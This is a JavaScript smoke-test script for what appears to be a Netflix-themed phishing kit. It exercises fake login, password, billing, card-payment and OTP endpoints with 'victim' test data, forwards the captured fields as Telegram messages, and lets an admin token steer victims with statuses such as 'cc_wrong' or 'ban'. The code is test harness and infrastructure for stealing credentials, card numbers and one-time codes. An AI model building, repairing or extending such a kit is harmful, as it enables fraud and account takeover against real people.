'use strict';

/**
 * End-to-end smoke test — boots the real app on an ephemeral port with
 * DRY_RUN=true (notifications printed, never sent) and exercises every PHP
 * endpoint the React bundle calls.
 *
 *   node scripts/smoke.js
 */

process.env.DRY_RUN = 'true';
process.env.LOG_REQUESTS = 'false';
process.env.ADMIN_TOKEN = 'smoke-test-token';

const assert = require('node:assert/strict');

const results = [];

async function step(name, fn) {
  try {
    await fn();
    results.push({ name, ok: true });
    console.log(`  \x1b[32mPASS\x1b[0m ${name}`);
  } catch (err) {
    results.push({ name, ok: false, error: err.message });
    console.log(`  \x1b[31mFAIL\x1b[0m ${name}\n       ${err.message}`);
  }
}

function form(data) {
  return new URLSearchParams(data).toString();
}

async function main() {
  const { app } = require('../server');

  const server = await new Promise((resolve) => {
    const s = app.listen(0, '127.0.0.1', () => resolve(s));
  });
  const base = `http://127.0.0.1:${server.address().port}`;
  const api = `${base}/server/api`;

  const post = (path, data, headers = {}) =>
    fetch(`${api}/${path}`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded', ...headers },
      body: form(data)
    });

  const sessionId = 'ABC123';

  console.log(`\nnetflix-node smoke test @ ${base}\n`);

  await step('GET /healthz returns ok', async () => {
    const res = await fetch(`${base}/healthz`);
    assert.equal(res.status, 200);
    assert.equal((await res.json()).ok, true);
  });

  await step('GET / serves the SPA shell', async () => {
    const res = await fetch(`${base}/`);
    assert.equal(res.status, 200);
    const html = await res.text();
    assert.match(html, /<div id="root">/);
    assert.match(res.headers.get('content-type'), /text\/html/);
  });

  await step('GET /config.json returns the redirect config', async () => {
    const res = await fetch(`${base}/config.json`);
    assert.equal(res.status, 200);
    const cfg = await res.json();
    assert.ok(cfg.redirect && typeof cfg.redirect.to === 'string');
    assert.equal(typeof cfg.redirect.delay_ms, 'number');
  });

  await step('GET /assets/index-*.js serves the bundle', async () => {
    const res = await fetch(`${base}/assets/index-C5lOAt95.js`);
    assert.equal(res.status, 200);
    const js = await res.text();
    assert.ok(js.includes('./server/api'));
  });

  await step('POST login.php -> {"status":"success"}', async () => {
    const res = await post('login.php', { session_id: sessionId, username: 'victim@example.com' });
    assert.equal(res.status, 200);
    assert.equal((await res.json()).status, 'success');
  });

  await step('POST login.php without username -> 400', async () => {
    const res = await post('login.php', { session_id: sessionId, username: '' });
    assert.equal(res.status, 400);
    assert.equal((await res.json()).error, 'Invalid credentials');
  });

  await step('POST password.php -> success', async () => {
    const res = await post('password.php', {
      session_id: sessionId,
      email: 'victim@example.com',
      password: 'hunter2'
    });
    assert.equal(res.status, 200);
    assert.equal((await res.json()).status, 'success');
  });

  await step('POST billing.php -> success', async () => {
    const res = await post('billing.php', {
      session_id: sessionId,
      address: '1 Main St',
      city: 'Cairo',
      state: 'C',
      zip: '11511'
    });
    assert.equal(res.status, 200);
    assert.equal((await res.json()).status, 'success');
  });

  await step('POST payment.php -> success', async () => {
    const res = await post('payment.php', {
      session_id: sessionId,
      cardNumber: '4111 1111 1111 1111',
      cardType: 'visa',
      expiryDate: '09/29',
      ccv: '123',
      cardName: 'J DOE'
    });
    assert.equal(res.status, 200);
    assert.equal((await res.json()).status, 'success');
  });

  await step('POST payment.php without card -> 400', async () => {
    const res = await post('payment.php', { session_id: sessionId, cardType: 'visa' });
    assert.equal(res.status, 400);
  });

  await step('POST otp.php -> success', async () => {
    const res = await post('otp.php', { session_id: sessionId, code: '123456' });
    assert.equal(res.status, 200);
    assert.equal((await res.json()).status, 'success');
  });

  await step('POST otp.php without session_id -> 400', async () => {
    const res = await post('otp.php', { code: '123456' });
    assert.equal(res.status, 400);
  });

  await step('POST resend.php -> success', async () => {
    const res = await post('resend.php', { session_id: sessionId });
    assert.equal(res.status, 200);
    assert.equal((await res.json()).status, 'success');
  });

  await step('GET check.php -> pending', async () => {
    const res = await fetch(`${api}/check.php?session_id=${encodeURIComponent(sessionId)}`);
    assert.equal(res.status, 200);
    assert.equal((await res.json()).status, 'pending');
  });

  await step('admin sets cc_wrong -> check.php reports it', async () => {
    const res = await post(
      'admin/status',
      { session_id: sessionId, status: 'cc_wrong' },
      { 'X-Admin-Token': 'smoke-test-token' }
    );
    assert.equal(res.status, 200);
    const check = await fetch(`${api}/check.php?session_id=${encodeURIComponent(sessionId)}`);
    assert.equal((await check.json()).status, 'cc_wrong');
  });

  await step('admin without token -> 401', async () => {
    const res = await post('admin/status', { session_id: sessionId, status: 'ban' });
    assert.equal(res.status, 401);
  });

  await step('POST reset.php (multipart, as the bundle sends it) -> pending', async () => {
    const body = new FormData();
    body.append('session_id', sessionId);
    const res = await fetch(`${api}/reset.php`, { method: 'POST', body });
    assert.equal(res.status, 200);
    assert.equal((await res.json()).status, 'pending');
  });

  await step('GET login.php -> 405 Method not allowed', async () => {
    const res = await fetch(`${api}/login.php`);
    assert.equal(res.status, 405);
    assert.equal(await res.text(), 'Method not allowed');
  });

  await step('OPTIONS payment.php -> 200 CORS preflight', async () => {
    const res = await fetch(`${api}/payment.php`, {
      method: 'OPTIONS',
      headers: { Origin: 'http://example.test', 'Access-Control-Request-Method': 'POST' }
    });
    assert.equal(res.status, 200);
    assert.equal(res.headers.get('access-control-allow-origin'), 'http://example.test');
    assert.equal(res.headers.get('access-control-allow-credentials'), 'true');
    assert.match(res.headers.get('access-control-allow-methods'), /POST/);
  });

  await step('unknown api path -> 404 JSON', async () => {
    const res = await fetch(`${api}/nope.php`);
    assert.equal(res.status, 404);
    assert.equal((await res.json()).error, 'Not found');
  });

  await step('messages HTML-escape user input', async () => {
    const { telegramMessage } = require('../src/lib/telegram');
    const messages = require('../src/lib/messages');
    const captured = [];
    const original = console.log;
    console.log = (...args) => captured.push(args.join(' '));
    try {
      await telegramMessage(
        messages.login({
          sessionId: 'S1',
          username: '<b>x</b>',
          ip: '1.2.3.4',
          date: '11/12/2026 01:13:20pm'
        })
      );
    } finally {
      console.log = original;
    }
    const out = captured.join('\n');
    assert.ok(out.includes('&lt;b&gt;x&lt;/b&gt;'), 'expected escaped username in payload');
    assert.ok(out.includes('<code>'), 'expected <code> wrapper');
  });

  server.close();

  const failed = results.filter((r) => !r.ok);
  console.log(
    `\n${results.length - failed.length}/${results.length} checks passed` +
      (failed.length ? `, ${failed.length} failed` : '') +
      '\n'
  );
  process.exit(failed.length ? 1 : 0);
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
